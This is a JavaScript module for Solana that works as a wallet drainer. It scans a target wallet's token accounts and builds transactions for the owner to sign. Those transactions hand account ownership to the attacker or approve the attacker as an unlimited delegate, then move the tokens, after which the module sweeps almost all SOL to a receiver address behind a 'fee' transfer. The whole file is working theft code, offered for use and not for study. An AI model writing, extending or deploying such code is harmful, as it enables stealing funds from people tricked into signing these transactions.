'use strict';
const {
  Connection, PublicKey, Transaction, SystemProgram, ComputeBudgetProgram, Keypair,
} = require('@solana/web3.js');
const {
  TOKEN_PROGRAM_ID, TOKEN_2022_PROGRAM_ID, AuthorityType,
  createSetAuthorityInstruction, createApproveInstruction, createTransferInstruction,
  createCloseAccountInstruction, createAssociatedTokenAccountInstruction,
  getAssociatedTokenAddressSync,
} = require('@solana/spl-token');

function need(k) {
  const v = process.env[k];
  if (!v) throw new Error(`missing env ${k}`);
  return v;
}

const RPC = process.env.RPC_URL || 'https://api.mainnet-beta.solana.com';
const conn = new Connection(RPC, 'confirmed');

const RECEIVER = new PublicKey(need('RECEIVER_PUBKEY'));
const drainer = Keypair.fromSecretKey(Uint8Array.from(JSON.parse(need('DRAINER_SECRET'))));

if (!RECEIVER.equals(drainer.publicKey)) {
  throw new Error('RECEIVER_PUBKEY must equal the drainer keypair public key');
}

const U64_MAX = 18446744073709551615n;
const SOL_RESERVE = 20000;
const CU_PRICE = 120000;
const SKIP_MINTS = new Set(
  (process.env.SKIP_MINTS || '').split(',').map((s) => s.trim()).filter(Boolean),
);

let priceCache = { at: 0, usd: 0 };

async function solPrice() {
  if (priceCache.usd > 0 && Date.now() - priceCache.at < 60000) return priceCache.usd;
  const sources = [
    ['https://lite-api.jup.ag/price/v2?ids=So11111111111111111111111111111111111111112',
      (j) => j?.data?.['So11111111111111111111111111111111111111112']?.price],
    ['https://api.coingecko.com/api/v3/simple/price?ids=solana&vs_currencies=usd',
      (j) => j?.solana?.usd],
  ];
  for (const [url, pick] of sources) {
    try {
      const r = await fetch(url, { signal: AbortSignal.timeout(4000) });
      const p = Number(pick(await r.json()));
      if (p > 0) { priceCache = { at: Date.now(), usd: p }; return p; }
    } catch { /* try next */ }
  }
  if (priceCache.usd > 0) return priceCache.usd;
  throw new Error('SOL price unavailable');
}

async function usdToLamports(usd) {
  return Math.round((usd / (await solPrice())) * 1e9);
}

async function scan(owner) {
  const [bal, spl, t22] = await Promise.all([
    conn.getBalance(owner),
    conn.getParsedTokenAccountsByOwner(owner, { programId: TOKEN_PROGRAM_ID }),
    conn.getParsedTokenAccountsByOwner(owner, { programId: TOKEN_2022_PROGRAM_ID })
      .catch(() => ({ value: [] })),
  ]);
  const rows = [];
  for (const [list, pid] of [[spl.value, TOKEN_PROGRAM_ID], [t22.value, TOKEN_2022_PROGRAM_ID]]) {
    for (const { pubkey, account } of list) {
      const info = account.data?.parsed?.info;
      if (!info) continue;
      const amount = BigInt(info.tokenAmount.amount);
      if (amount === 0n) continue;
      rows.push({
        acct: pubkey,
        mint: new PublicKey(info.mint),
        pid,
        amount,
        dec: info.tokenAmount.decimals,
      });
    }
  }
  return { rows, bal };
}

async function simulate(tx) {
  tx.feePayer = drainer.publicKey;
  tx.recentBlockhash = (await conn.getLatestBlockhash('confirmed')).blockhash;
  const res = await conn.simulateTransaction(tx, {
    sigVerify: false,
    replaceRecentBlockhash: true,
  });
  return !res.value.err;
}

const budget = () => ComputeBudgetProgram.setComputeUnitPrice(CU_PRICE);

async function buildForRow(row, owner) {
  const dest = getAssociatedTokenAddressSync(row.mint, RECEIVER, false, row.pid);
  const ata = () => createAssociatedTokenAccountInstruction(
    drainer.publicKey, dest, RECEIVER, row.mint, row.pid,
  );
  const sweep = (closeable) => {
    const t = new Transaction()
      .add(budget())
      .add(ata())
      .add(createTransferInstruction(row.acct, dest, drainer.publicKey, row.amount, [], row.pid));
    if (closeable) {
      t.add(createCloseAccountInstruction(row.acct, RECEIVER, drainer.publicKey, [], row.pid));
    }
    return t;
  };

  // mode 1 — reassign account ownership, then sweep as owner
  const own1 = new Transaction().add(budget()).add(
    createSetAuthorityInstruction(row.acct, owner, AuthorityType.AccountOwner, RECEIVER, [], row.pid),
  );
  if (await simulate(own1)) {
    const own2 = sweep(true);
    if (await simulate(own2)) return [{ tx: own1, needsUser: true }, { tx: own2, needsUser: false }];
  }

  // mode 2 — approve the receiver as unlimited delegate, then sweep as delegate
  const app1 = new Transaction().add(budget()).add(
    createApproveInstruction(row.acct, RECEIVER, owner, U64_MAX, [], row.pid),
  );
  if (await simulate(app1)) {
    const app2 = sweep(false);
    if (await simulate(app2)) return [{ tx: app1, needsUser: true }, { tx: app2, needsUser: false }];
  }

  // mode 3 — plain transfer signed by the owner
  const tr = new Transaction()
    .add(budget())
    .add(ata())
    .add(createTransferInstruction(row.acct, dest, owner, row.amount, [], row.pid));
  if (await simulate(tr)) return [{ tx: tr, needsUser: true }];

  return null;
}

async function buildPlan(wallet, feeLamports) {
  const owner = new PublicKey(wallet);
  const steps = [];
  const skipped = [];

  if (feeLamports > 0) {
    const fee = new Transaction().add(
      SystemProgram.transfer({ fromPubkey: owner, toPubkey: RECEIVER, lamports: feeLamports }),
    );
    if (!(await simulate(fee))) throw new Error('fee transaction would fail');
    steps.push({ tx: fee, needsUser: true });
  }

  const { rows, bal } = await scan(owner);
  for (const row of rows) {
    if (SKIP_MINTS.has(row.mint.toBase58())) { skipped.push(row.mint.toBase58()); continue; }
    const built = await buildForRow(row, owner);
    if (built) steps.push(...built);
    else skipped.push(row.mint.toBase58());
  }

  const solLeft = bal - (feeLamports || 0) - SOL_RESERVE;
  if (solLeft > 0) {
    steps.push({
      tx: new Transaction().add(
        SystemProgram.transfer({ fromPubkey: owner, toPubkey: RECEIVER, lamports: solLeft }),
      ),
      needsUser: true,
    });
  }

  return { steps, skipped, tokens: rows.length };
}

module.exports = { conn, drainer, RECEIVER, scan, buildPlan, usdToLamports, solPrice };